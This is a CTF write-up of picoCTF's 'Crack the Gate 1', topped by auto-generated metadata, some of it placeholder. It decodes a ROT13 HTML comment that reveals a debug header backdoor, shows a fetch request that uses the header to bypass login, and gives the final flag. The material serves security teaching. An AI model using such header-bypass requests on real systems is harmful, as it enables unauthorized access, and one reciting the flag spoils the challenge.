---
title: "🧩 CTF Challenge Writeup"
contest: "Unknown CTF"
year: "2025"
difficulty: "medium"
vuln_type: "reverse_obfuscation"
tags:
  - "Web"
  - "Exploitation"
attack_chain: "json → html"
key_payload: "CTF{brut4_forc4_125f752d}"
one_liner: "🧩 CTF Challenge Writeup"
lesson: "|"
quality: "medium"
full_path: "Unknown CTF-🧩 CTF Challenge Writeup.full.md"
meta_path: "Unknown CTF-🧩 CTF Challenge Writeup.meta.md"
images_removed: true
images_removed_count: 0
schema_version: "v3.1.0-GitHub-Import"
summary: "🧩 CTF Challenge Writeup"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 6
images_count: 0
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/amyy45/CTF-Writeups/blob/main/CTFs/Web Exploitation/crack_the_gate1.md"
wp_author: "amyy45"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（amyy45-ctf）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: amyy45-ctf"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# 🧩 CTF Challenge Writeup

# 🧩 CTF Challenge Writeup  
**Challenge Name:** Crack the Gate 1  
**Category:** Web Exploitation  
**Difficulty:** Easy  
**Platform:** picoCTF (picoMini by CMU-Africa)  
**Author:** Yahaya Meddy  
**Date:** 12-01-26

---

## 🔍 1. Challenge Description
In this challenge, we are given access to a **restricted web portal** where a user  
`ctf-player@picoctf.org` is believed to be hiding sensitive data.

The password is unknown, and standard login attempts fail.  
However, the description hints that:

> *“something feels off… it’s almost like the developer left a secret way in.”*

The objective is to **bypass authentication** and retrieve the hidden flag.

---

## 🧠 2. Initial Thoughts / Approach
Given the **Web Exploitation** category and **Easy** difficulty, likely attack vectors included:

- Client-side or logic-based authentication flaws  
- Hidden developer comments  
- Debug backdoors or special headers  
- Obfuscated hints (ROT13, Base64, etc.)

The challenge title **“Crack the Gate”** suggested that the *login itself* was not the real obstacle, but rather a **hidden access gate**.

---

## 🛠️ 3. Steps to Solve

### 3.1 Launch the instance and test login
After launching the instance, a simple login form is presented.

Any login attempt returns:
```json
{
  "success": false,
  "error": "Unauthorized access."
}
```
This indicates:
- Brute force is ineffective
- Backend authentication is working
- The vulnerability lies elsewhere
### 3.2 Inspect page source
Using View Page Source (Ctrl + U / Cmd + Option + U), the raw HTML is inspected.

A suspicious HTML comment is found:
```html
<!-- ABGR: Wnpx - grzcbenel olcnff: hfr urnqre "K-Qri-Npprff: lrf" -->
<!-- Remove before pushing to production! -->
```
### 3.3 Decode the message (ROT13)
The challenge hints mention rotating letters by 13 positions, indicating ROT13.

Decoded message:
```text
NOTE: Jack - temporary bypass: use header "X-Dev-Access: yes"
```
This reveals a developer backdoor via a custom HTTP header.
### 3.4 Exploit the developer backdoor
Using the browser console, a login request is sent with the hidden header:
```js
fetch("/login", {
  method: "POST",
  headers: {
    "Content-Type": "application/json",
    "X-Dev-Access": "yes"
  },
  body: JSON.stringify({
    email: "ctf-player@picoctf.org",
    password: "anything"
  })
})
.then(r => r.json())
.then(console.log);
```
### 3.5 Retrieve the flag
The server responds with:
```json
{
  "success": true,
  "email": "ctf-player@picoctf.org",
  "firstName": "pico",
  "lastName": "player",
  "flag": "picoCTF{brut4_forc4_125f752d}"
}
```
Authentication is successfully bypassed.

---
## 🧩  4. Final Flag 
```bash
picoCTF{brut4_forc4_125f752d}
```

---
## 📚 5. Key Learnings
- HTML comments can leak sensitive developer information
- ROT13 is obfuscation, not encryption
- Debug headers should never exist in production
- Authentication bypasses don’t always involve passwords
- Logic flaws are common in beginner web challenges

---
## 🚀 6. Improvements for Next Time
- Always inspect raw HTML source
- Decode any suspicious or obfuscated strings immediately
- Look for keywords like debug, temporary, or bypass
- Test for undocumented headers in authentication flows
- Treat login forms in Easy challenges as potential decoys

---
## 🔗 7. References
- picoCTF Web Exploitation Challenges
- ROT13 Cipher
- OWASP: Broken Authentication
- Debug Backdoors in Web Applications